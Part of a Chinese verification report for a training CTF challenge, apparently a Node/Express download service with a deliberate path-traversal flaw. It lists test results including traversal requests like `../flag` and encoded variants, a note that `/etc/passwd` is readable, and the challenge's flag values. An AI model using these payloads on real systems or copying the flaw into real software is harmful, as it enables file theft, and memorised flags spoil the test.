| 正常资料下载 | ✅ `product-manual.md` 3999 字节 `text/markdown; charset=utf-8`；`training-guide.txt` 3861 字节 `text/plain; charset=utf-8`；`quarterly-report.txt` 3597 字节 `text/plain; charset=utf-8`；均为 `Content-Disposition: attachment; filename="..."`，长度与内容匹配 |
| 非法输入 | ✅ 缺失/空/数组 `file` 参数 → 400；不存在文件 → 404 友好页（2211 字节，无内部路径/堆栈）；NUL、目录、对象参数 → 404/400，服务不崩溃 |
| 直接访问 flag | ✅ `/flag`、`/flag.txt`、`/app/flag`、`/static/flag`、`/static/flag.txt`、`/docs/flag` 均为 404；`/docs/product-manual.md`、`/static/docs/product-manual.md`、`/static/product-manual.md` 均为 404（公开资料不被静态直出） |
| 路径遍历利用 | ✅ `GET /download?file=../flag` → `200`、42 字节、`application/octet-stream`、`attachment; filename="flag"`；`..%2Fflag`、`%2e%2e%2fflag`、`/app/flag` 同样返回相同 flag；`%252e%252e%252fflag` 返回 404（单次解码） |
| `/verify` 正反例 | ✅ 从遍历获取的 flag → `{"passed":true}`；错误、缺失、空串、数字/数组/对象、畸形 JSON、`text/plain` 请求体 → `{"passed":false}`；9 个 `/verify` 响应均未回显 flag |
| 漏洞后业务回归 | ✅ 利用与畸形请求后，首页 200、公开资料下载仍为 3999 字节原件、`/healthz` 200 |
| 自动冒烟测试 | ✅ **37/37 通过**（最终输出见 [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)） |
| 自定义 FLAG 双实例 | ✅ 临时实例 B（项目 `cns-path-traversal-custom`，端口 18019，`FLAG=flag{custom_path_traversal_instance_b_5e8a1f47}`）冒烟 **37/37**；B 拒绝开发默认值、A 拒绝自定义值；B 已 `down`，A 保持 healthy |
| 非 root / 最小权限 | ✅ 容器内 `id` 为 `uid=1000(node) gid=1000(node)`；`entrypoint.sh`、`node`、Nginx master/worker 全部 uid 1000；PID 1、Node 及健康检查子进程 CapInh/Prm/Eff/Bnd/Amb 全 0；`CapDrop=["ALL"]`、`CapAdd=null` |
| flag 文件权限 | ✅ `/app/flag` 为 `600 node:node`（42 字节）；`/app`、`/app/docs`、`/app/public` 为 root 所有的 755；`/app/flag.txt` 为 644 的开发回退值（非运行时自定义值，不对外提供） |
| 日志不泄露 | ✅ Docker 日志中 `flag{` 计数为 0；Nginx `access.log` / `error.log` 中 `flag{` 计数均为 0；入口日志只说明已写入、不输出值 |
| 资源占用 | ✅ 256MiB 限制下，`memory.peak=62,943,232` 字节 ≈ **60.03 MiB**（最终冒烟后），`memory.current=24,117,248` 字节 ≈ 23.0 MiB；`memory.events` 的 `max/oom/oom_kill` 全为 0；`docker stats` 快照约 19.35MiB / 256MiB |
| 真实浏览器截图 | ✅ [`01-dochub-home.png`](docs/evidence/01-dochub-home.png)（首页，1440×1220）、[`02-doc-not-found.png`](docs/evidence/02-doc-not-found.png)（404 页面，1440×1220），Edge 无头实际渲染 |
| 交付边界 | ✅ 仅操作本场景目录与 `cns-path-traversal` / 临时 `cns-path-traversal-custom` 两个 Compose 项目；未停止/修改其他场景容器；未操作 Git；`meta.json` 未改动 |

证据文件：

- [`smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)、[`custom-flag-smoke-test-output.txt`](docs/evidence/custom-flag-smoke-test-output.txt)
- [`http-probes.txt`](docs/evidence/http-probes.txt)、[`edge-probes.txt`](docs/evidence/edge-probes.txt)、[`runtime-inspection.txt`](docs/evidence/runtime-inspection.txt)
- [`build-output.txt`](docs/evidence/build-output.txt)、[`compose-up-output.txt`](docs/evidence/compose-up-output.txt)、[`custom-instance-up-output.txt`](docs/evidence/custom-instance-up-output.txt)、[`custom-instance-down-output.txt`](docs/evidence/custom-instance-down-output.txt)、[`custom-flag-cross-verify.txt`](docs/evidence/custom-flag-cross-verify.txt)

---

## 十、边界说明与注意事项

1. **仅教学使用**：漏洞是刻意保留的。路径遍历使运行用户（uid 1000）可读的任意本地文件都可能被读取（不仅 `/app/flag`，`/etc/passwd` 等也可被读取，见 `edge-probes.txt`），不要暴露到公网、校园网公共网段或生产环境；应由平台在外层隔离并限制访问。
2. **flag 生命周期**：默认开发 flag 为 `flag{dev_path_traversal_node_express_2026}`；生产必须由调度器通过 `FLAG` 注入唯一值。入口脚本每次启动都会把当前 `FLAG` 写入 `/app/flag`（0600），`/verify` 比较当前进程环境变量。`restart` 会重新执行入口；重建容器（`down` 后 `up`）时由 Compose 传入新的 `FLAG`。本交付无卷、无状态，flag 不写入日志。
3. **开发回退文件**：镜像内 `/app/flag.txt` 保留开发默认值（644），仅在 `FLAG` 为空时作为回退；它不是对外静态资源，也没有路由。注入自定义 `FLAG` 后，该文件仍只是开发默认值，不包含当前运行时 flag。生产调度必须显式注入，不能依赖默认值。
4. **根文件系统可写性**：`/app/flag` 需要由入口脚本以 uid 1000 覆盖写入，因此镜像预置了 `node:node 0600` 的 `/app/flag`；当前未启用 `read_only` 根文件系统。若调度器强制 `read_only: true`，需另行把 `/app/flag` 改为 tmpfs 或重新设计入口，否则容器会启动失败。
5. **Nginx 组件说明**：Nginx 是矩阵要求的反向代理中间件，与 Express 位于同一容器（单容器交付）；它只代理请求与添加安全响应头，不直接提供 `/app/docs` 或 `/app/flag`。Express 仅绑定 `127.0.0.1:3001`，宿主只发布容器 `3000`。
6. **公开资料与数据**：资料内容为教学场景构造的虚构业务文档（产品手册、培训资料、季度报告）；无数据库、无上传、无持久化。下载行为不修改服务端状态，因此冒烟脚本可重复运行。
7. **验证环境事项**：Nginx 与 Node 同容器运行，内存限制针对整个容器；实测峰值约 60 MiB / 256 MiB，留下充足余量。首次构建需要访问基础镜像、Debian 主仓库与 npm registry（Dockerfile 使用 `registry.npmmirror.com` 并带重试）；正常运行与漏洞验证不依赖外网。
8. **截图与浏览器**：截图由 Edge 159 无头 CLI 生成（1440×1220、zh-CN 系统字体）。本机 Edge 启动时的 `plugin_browser_pipe`/`QQBrowser` 提示是 Edge 自身组件与导入器日志，不影响页面渲染与截图文件。截图见 `docs/evidence/`。
9. **目录与元数据**：目录名按《调度需求文档》使用 `challenges/path-traversal-node-express/`，与 `meta.json.id` 一致；`meta.json` 的 `id` / `category` / `owasp` / 端口 / 内存限制 / `flagType` / `verifyPath` / `timeoutMinutes` 等均保持原有字段，未改动。题面、Hint 与「提交 Flag」由 `fd` 平台承载；首页不提供这些入口。
10. **遗留事项**：无阻塞性遗留问题；主实例 `cns-path-traversal-app-1` 保持运行且 healthy，临时实例 B 已移除。`/verify` 无认证、靶场无速率限制属于有意的教学简化，需由调度平台控制访问；不要直接公开实例。该目录已按要求同步到 `fd/challenges/`，可由项目统一流程接入调度器。
